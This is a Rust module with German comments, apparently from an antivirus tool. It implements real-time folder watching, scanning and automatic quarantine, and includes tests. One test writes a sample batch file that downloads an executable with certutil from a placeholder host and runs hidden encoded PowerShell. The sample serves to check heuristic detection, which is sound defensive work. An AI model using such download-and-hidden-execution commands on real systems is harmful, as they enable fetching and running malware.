//! Echtzeitschutz im User-Mode: überwacht Ordner mit dem Dateisystem-Watcher des Betriebssystems
//! und scannt neue oder geänderte Dateien, sobald sie fertig geschrieben sind.
//!
//! Grenze gegenüber einem Kernel-Minifilter: Der Fund wird *nach* dem Schreiben gemeldet.
//! Die Datei kann in der kurzen Zeit bis zum Scan bereits gestartet werden.

use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant, SystemTime};

use crossbeam_channel::{Receiver, RecvTimeoutError, unbounded};
use notify::{EventKind, RecursiveMode, Watcher};

use crate::engine::{Engine, FileStatus};
use crate::error::{Error, Result};
use crate::quarantine::{Quarantine, QuarantineItem};
use crate::scanner::Wake;
use crate::types::{Detection, Verdict};

/// So lange muss eine Datei unverändert bleiben, bevor sie gescannt wird.
const SETTLE: Duration = Duration::from_millis(700);
/// Unveränderte Dateien werden innerhalb dieses Fensters nicht erneut gescannt.
const RESCAN_WINDOW: Duration = Duration::from_secs(60);
const TEMP_SUFFIXES: &[&str] = &[".crdownload", ".part", ".partial", ".download", ".tmp", ".temp", ".opdownload"];

#[derive(Debug, Clone)]
#[allow(clippy::large_enum_variant)]
pub enum RealtimeEvent {
    Started { dirs: Vec<PathBuf> },
    Scanned { path: PathBuf },
    Detected { detection: Detection, quarantined: Option<QuarantineItem>, error: Option<String> },
    WatchError(String),
}

pub struct RealtimeGuard {
    pub events: Receiver<RealtimeEvent>,
    stop: Arc<AtomicBool>,
    _watcher: notify::RecommendedWatcher,
}

impl Drop for RealtimeGuard {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
    }
}

fn is_ignored(path: &Path, quarantine_dir: Option<&Path>) -> bool {
    if quarantine_dir.is_some_and(|q| path.starts_with(q)) {
        return true;
    }
    let name = path.file_name().map(|n| n.to_string_lossy().to_ascii_lowercase()).unwrap_or_default();
    name.starts_with("~$") || TEMP_SUFFIXES.iter().any(|s| name.ends_with(s))
}

/// Startet die Überwachung von `dirs`. Gefundene Bedrohungen werden – falls `auto_quarantine` –
/// sofort isoliert.
pub fn start(
    engine: Arc<Engine>,
    quarantine: Option<Arc<Quarantine>>,
    dirs: Vec<PathBuf>,
    auto_quarantine: bool,
    wake: Option<Wake>,
) -> Result<RealtimeGuard> {
    let (path_tx, path_rx) = unbounded::<PathBuf>();
    let (ev_tx, ev_rx) = unbounded::<RealtimeEvent>();
    let stop = Arc::new(AtomicBool::new(false));

    let ev_tx_watch = ev_tx.clone();
    let wake_watch = wake.clone();
    let mut watcher = notify::recommended_watcher(move |res: notify::Result<notify::Event>| match res {
        Ok(event) => {
            if matches!(event.kind, EventKind::Create(_) | EventKind::Modify(_) | EventKind::Any) {
                for p in event.paths {
                    let _ = path_tx.send(p);
                }
            }
        }
        Err(e) => {
            let _ = ev_tx_watch.send(RealtimeEvent::WatchError(e.to_string()));
            if let Some(w) = &wake_watch {
                w();
            }
        }
    })
    .map_err(|e| Error::Other(format!("Dateiüberwachung konnte nicht gestartet werden: {e}")))?;

    let mut watched = Vec::new();
    for d in &dirs {
        match watcher.watch(d, RecursiveMode::Recursive) {
            Ok(()) => watched.push(d.clone()),
            Err(e) => {
                let _ = ev_tx.send(RealtimeEvent::WatchError(format!("{}: {e}", d.display())));
            }
        }
    }
    if watched.is_empty() {
        return Err(Error::Other("Kein Ordner konnte überwacht werden".into()));
    }
    let _ = ev_tx.send(RealtimeEvent::Started { dirs: watched });

    let stop_worker = stop.clone();
    std::thread::Builder::new()
        .name("sentinel-realtime".into())
        .spawn(move || worker(engine, quarantine, auto_quarantine, path_rx, ev_tx, stop_worker, wake))
        .map_err(|e| Error::Other(e.to_string()))?;

    Ok(RealtimeGuard { events: ev_rx, stop, _watcher: watcher })
}

struct Pending {
    last_event: Instant,
    last_size: Option<u64>,
}

fn worker(
    engine: Arc<Engine>,
    quarantine: Option<Arc<Quarantine>>,
    auto_quarantine: bool,
    rx: Receiver<PathBuf>,
    tx: crossbeam_channel::Sender<RealtimeEvent>,
    stop: Arc<AtomicBool>,
    wake: Option<Wake>,
) {
    let send = |ev: RealtimeEvent| {
        let _ = tx.send(ev);
        if let Some(w) = &wake {
            w();
        }
    };
    let qdir = quarantine.as_ref().map(|q| q.dir().to_path_buf());
    let mut pending: HashMap<PathBuf, Pending> = HashMap::new();
    let mut recent: HashMap<PathBuf, (Instant, u64, Option<SystemTime>)> = HashMap::new();

    while !stop.load(Ordering::SeqCst) {
        match rx.recv_timeout(Duration::from_millis(200)) {
            Ok(path) => {
                if !is_ignored(&path, qdir.as_deref()) {
                    pending
                        .entry(path)
                        .and_modify(|p| p.last_event = Instant::now())
                        .or_insert(Pending { last_event: Instant::now(), last_size: None });
                }
                // weitere bereits wartende Ereignisse abholen
                while let Ok(path) = rx.try_recv() {
                    if !is_ignored(&path, qdir.as_deref()) {
                        pending
                            .entry(path)
                            .and_modify(|p| p.last_event = Instant::now())
                            .or_insert(Pending { last_event: Instant::now(), last_size: None });
                    }
                }
            }
            Err(RecvTimeoutError::Timeout) => {}
            Err(RecvTimeoutError::Disconnected) => break,
        }

        let ready: Vec<PathBuf> = pending.iter().filter(|(_, p)| p.last_event.elapsed() >= SETTLE).map(|(k, _)| k.clone()).collect();
        for path in ready {
            let Ok(meta) = std::fs::symlink_metadata(&path) else {
                pending.remove(&path);
                continue;
            };
            if !meta.is_file() {
                pending.remove(&path);
                continue;
            }
            let size = meta.len();
            let p = pending.get_mut(&path).expect("vorhanden");
            if p.last_size != Some(size) {
                // Größe hat sich seit der letzten Messung verändert: noch nicht fertig geschrieben
                p.last_size = Some(size);
                p.last_event = Instant::now() - SETTLE + Duration::from_millis(300);
                continue;
            }
            pending.remove(&path);

            let mtime = meta.modified().ok();
            if let Some((when, s, m)) = recent.get(&path)
                && *s == size
                && *m == mtime
                && when.elapsed() < RESCAN_WINDOW
            {
                continue;
            }
            recent.insert(path.clone(), (Instant::now(), size, mtime));
            if recent.len() > 5000 {
                recent.retain(|_, (when, _, _)| when.elapsed() < RESCAN_WINDOW);
            }

            let outcome = engine.scan_file(&path);
            if matches!(outcome.status, FileStatus::Error(_) | FileStatus::Excluded | FileStatus::NotRegular) {
                continue;
            }
            if outcome.detections.is_empty() {
                send(RealtimeEvent::Scanned { path });
                continue;
            }
            let mut quarantined = None;
            let mut error = None;
            // Nur eindeutig schädliche Funde werden automatisch isoliert; Verdächtiges (Heuristik) wird gemeldet,
            // damit ein Fehlalarm keine legitime Datei „verschwinden“ lässt.
            let worst = outcome.detections.iter().position(|d| d.verdict == Verdict::Malicious);
            if auto_quarantine && let (Some(q), Some(w)) = (&quarantine, worst) {
                match q.add(&path, &outcome.detections[w]) {
                    Ok(item) => quarantined = Some(item),
                    Err(e) => error = Some(e.to_string()),
                }
            }
            for (i, detection) in outcome.detections.into_iter().enumerate() {
                let first = Some(i) == worst || (worst.is_none() && i == 0);
                send(RealtimeEvent::Detected {
                    detection,
                    quarantined: if first { quarantined.clone() } else { None },
                    error: if first { error.clone() } else { None },
                });
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::Settings;
    use crate::signatures::SignatureDb;
    use crate::testfiles;

    fn wait_for<F: FnMut(&RealtimeEvent) -> bool>(rx: &Receiver<RealtimeEvent>, secs: u64, mut f: F) -> Option<RealtimeEvent> {
        let deadline = Instant::now() + Duration::from_secs(secs);
        while Instant::now() < deadline {
            if let Ok(ev) = rx.recv_timeout(Duration::from_millis(200))
                && f(&ev)
            {
                return Some(ev);
            }
        }
        None
    }

    #[test]
    fn detects_and_quarantines_new_files() {
        let dir = tempfile::tempdir().unwrap();
        let watch = dir.path().join("watch");
        std::fs::create_dir(&watch).unwrap();
        let engine = Arc::new(Engine::new(Arc::new(SignatureDb::builtin()), Settings::default()));
        let q = Arc::new(Quarantine::open(dir.path().join("q")).unwrap());
        let guard = start(engine, Some(q.clone()), vec![watch.clone()], true, None).unwrap();
        wait_for(&guard.events, 5, |e| matches!(e, RealtimeEvent::Started { .. })).expect("Start-Ereignis");

        // sauber
        std::fs::write(watch.join("ok.txt"), b"hallo").unwrap();
        wait_for(&guard.events, 20, |e| matches!(e, RealtimeEvent::Scanned { .. })).expect("sauberer Scan");

        // Schädling
        let bad = watch.join("download.txt");
        testfiles::write_sentinel_test(&bad).unwrap();
        let ev = wait_for(&guard.events, 20, |e| matches!(e, RealtimeEvent::Detected { .. })).expect("Fund");
        let RealtimeEvent::Detected { quarantined, error, .. } = ev else { unreachable!() };
        assert!(error.is_none(), "{error:?}");
        assert!(quarantined.is_some());
        assert!(!bad.exists(), "Datei muss isoliert sein");
        assert_eq!(q.list().len(), 1);
    }

    #[test]
    fn suspicious_files_are_reported_but_not_quarantined() {
        let dir = tempfile::tempdir().unwrap();
        let watch = dir.path().join("watch");
        std::fs::create_dir(&watch).unwrap();
        let engine = Arc::new(Engine::new(Arc::new(SignatureDb::builtin()), Settings::default()));
        let q = Arc::new(Quarantine::open(dir.path().join("q")).unwrap());
        let guard = start(engine, Some(q.clone()), vec![watch.clone()], true, None).unwrap();
        wait_for(&guard.events, 5, |e| matches!(e, RealtimeEvent::Started { .. })).expect("Start-Ereignis");

        // 30 (certutil-Download) + 25 (versteckte PowerShell) = 55 Punkte -> „verdächtig“, nicht „schädlich“
        let script = watch.join("setup-helper.bat");
        std::fs::write(
            &script,
            crate::heuristics::util::obf_str!("@echo off\r\ncertutil -urlcache -f http://x.test/a a.exe\r\npowershell -w hidden -enc AAAA\r\n"),
        )
        .unwrap();
        let ev = wait_for(&guard.events, 20, |e| matches!(e, RealtimeEvent::Detected { .. })).expect("Fund");
        let RealtimeEvent::Detected { detection, quarantined, .. } = ev else { unreachable!() };
        assert_eq!(detection.verdict, Verdict::Suspicious);
        assert!(quarantined.is_none());
        assert!(script.exists(), "verdächtige Dateien bleiben liegen");
        assert!(q.list().is_empty());
    }

    #[test]
    fn temp_downloads_are_ignored() {
        assert!(is_ignored(Path::new("/x/file.crdownload"), None));
        assert!(is_ignored(Path::new("/x/~$doc.docx"), None));
        assert!(!is_ignored(Path::new("/x/setup.exe"), None));
        assert!(is_ignored(Path::new("/q/abc.sqf"), Some(Path::new("/q"))));
    }
}
